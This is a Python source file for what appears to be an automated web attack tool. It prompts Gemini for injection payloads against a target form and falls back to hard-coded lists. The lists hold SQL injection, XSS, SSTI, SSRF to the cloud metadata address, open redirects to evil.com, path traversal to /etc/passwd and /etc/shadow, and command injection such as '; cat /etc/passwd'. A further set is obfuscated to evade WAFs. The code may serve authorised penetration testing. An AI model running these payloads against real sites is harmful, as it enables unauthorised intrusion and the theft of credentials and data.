from google import genai
import json
import os
from dotenv import load_dotenv
load_dotenv()
API_KEY = os.getenv("GEMINI_API_KEY")
client  = genai.Client(api_key=API_KEY)

SIMPLE_PAYLOADS = {
    "sqli": [
        "' OR '1'='1",
        "' OR 1=1--",
        "admin'--",
        "' OR 1=1#",
        "') OR ('1'='1",
        "' UNION SELECT null,null,null--",
        "' AND EXTRACTVALUE(1,CONCAT(0x7e,VERSION()))--",
        "' OR SLEEP(5)--",
        "' OR 0x31=0x31--",
        "' OR char(49)=char(49)--",
    ],
    "xss": [
        "<script>alert(1)</script>",
        "<img src=x onerror=alert(1)>",
        "<svg onload=alert(1)>",
        "'><script>alert(1)</script>",
        "<ScRiPt>alert(1)</ScRiPt>",
        "<body onload=alert(1)>",
        "<input onfocus=alert(1) autofocus>",
        "<details open ontoggle=alert(1)>",
        "javascript:alert(1)",
        "<iframe src=javascript:alert(1)>",
    ],
    "time_sqli": [
        "' AND SLEEP(5)--",
        "1' AND SLEEP(5)--",
        "' OR SLEEP(5)--",
        "'; SELECT SLEEP(5)--",
        "1 AND SLEEP(5)--",
        "'; WAITFOR DELAY '0:0:5'--",
        "' AND SLEEP(5)-- -",
        "1' AND SLEEP(5)-- -",
    ],
    "ssti": [
        "{{7*7}}",
        "${7*7}",
        "<%= 7*7 %>",
        "{{config}}",
        "${class.getResource('')}",
        "{{7*'7'}}",
        "{{'7'*7}}",
        "#{7*7}",
    ],
    "blind_sqli": [
        "1' AND 1=1 -- -",
        "1' AND 1=2 -- -",
        "1' AND substring(database(),1,1)='d' -- -",
        "1' AND length(database())>0 -- -",
        "' AND '1'='1",
    ],
    "open_redirect": [
        "//evil.com",
        "https://evil.com",
        "//evil.com/%2F..",
        "/\\evil.com",
        "////evil.com",
        "/%09/evil.com",
        "//google.com@evil.com",
        "https:evil.com",
    ],
    "ssrf": [
        "http://127.0.0.1",
        "http://localhost",
        "http://0.0.0.0",
        "http://127.0.0.1:22",
        "http://127.0.0.1:3306",
        "http://169.254.169.254",
        "http://169.254.169.254/latest/meta-data/",
        "http://[::1]",
    ],
    "path_traversal": [
        "../etc/passwd",
        "../../etc/passwd",
        "../../../etc/passwd",
        "../../../../etc/passwd",
        "..%2Fetc%2Fpasswd",
        "..%252Fetc%252Fpasswd",
        "%2e%2e%2fetc%2fpasswd",
        "....//....//etc/passwd",
        "../etc/shadow",
        "../windows/win.ini",
    ],
    "cmd_injection": [
        "; ls",
        "| ls",
        "&& ls",
        "; cat /etc/passwd",
        "| cat /etc/passwd",
        "; id",
        "| id",
        "`id`",
        "$(id)",
        "; sleep 5",
        "| sleep 5",
    ],
}

WAF_PAYLOADS = {
    "sqli": [
        "' OR/**/1=1-- -",
        "%27%20OR%201%3D1--",
        "' oR '1'='1",
        "'/**/OR/**/1=1--",
        "' OR '1'='1' -- -",
    ],
    "xss": [
        "<ScRiPt>alert(1)</ScRiPt>",
        "%3Cscript%3Ealert(1)%3C/script%3E",
        "<img/src=x onerror=alert(1)>",
        "<svg/onload=alert(1)>",
        "<SCRIPT>alert(1)</SCRIPT>",
    ],
    "time_sqli": [
        "' AND/**/SLEEP(5)-- -",
        "'/**/AND/**/SLEEP(5)--",
        "%27%20AND%20SLEEP(5)--",
        "1'/**/AND/**/SLEEP(5)--",
        "' AND SLEEP(5)-- -",
    ],
    "ssti": [
        "{{7*7}}",
        "${7*7}",
        "{{7*'7'}}",
        "{{'7'*7}}",
        "{{config}}",
    ],
    "blind_sqli": [
        "1'/**/AND/**/1=1-- -",
        "1'/**/AND/**/1=2-- -",
        "%271%20AND%201%3D1--",
        "1' AND/**/1=1-- -",
        "1' AND/**/1=2-- -",
    ],
    "open_redirect": [
        "//evil.com",
        "https://evil.com",
        "/\\evil.com",
        "////evil.com",
        "/%09/evil.com",
    ],
    "ssrf": [
        "http://127.0.0.1",
        "http://localhost",
        "http://0.0.0.0",
        "http://169.254.169.254",
        "http://[::1]",
    ],
    "path_traversal": [
        "../etc/passwd",
        "..%2Fetc%2Fpasswd",
        "..%252Fetc%252Fpasswd",
        "%2e%2e%2fetc%2fpasswd",
        "....//....//etc/passwd",
    ],
    "cmd_injection": [
        "; ls",
        "| ls",
        "; id",
        "$(id)",
        "`id`",
    ],
}

def generate_payloads(form: dict, vuln_type: str, previous_response: str = "", use_waf: bool = False) -> list:
    context = f"""You are an expert web penetration tester.
Generate exactly 5 attack payloads for this form.
Return ONLY a JSON array of strings. Nothing else. No explanation.
Form URL: {form['url']}
Method: {form['method']}
Input fields: {json.dumps(form['inputs'])}
Vulnerability type: {vuln_type}
"""
    if previous_response:
        context += f"\nPrevious hint: {previous_response[:200]}"
    try:
        response = client.models.generate_content(
            model="gemini-2.0-flash",
            contents=context
        )
        raw = response.text.strip()
        raw = raw.replace("```json", "").replace("```", "").strip()
        return json.loads(raw)
    except Exception:
        if use_waf:
            return WAF_PAYLOADS.get(vuln_type, SIMPLE_PAYLOADS.get(vuln_type, ["test"]))
        return SIMPLE_PAYLOADS.get(vuln_type, ["test"])

def generate_blind_sqli_payloads(form: dict, previous_response: str = "") -> list:
    context = f"""You are an expert web penetration tester.
Generate exactly 5 boolean-based blind SQL injection payloads.
Return ONLY a JSON array of strings. Nothing else.
Form URL: {form['url']}
Input fields: {json.dumps(form['inputs'])}
"""
    try:
        response = client.models.generate_content(
            model="gemini-2.0-flash",
            contents=context
        )
        raw = response.text.strip()
        raw = raw.replace("```json", "").replace("```", "").strip()
        return json.loads(raw)
    except Exception:
        return SIMPLE_PAYLOADS["blind_sqli"]
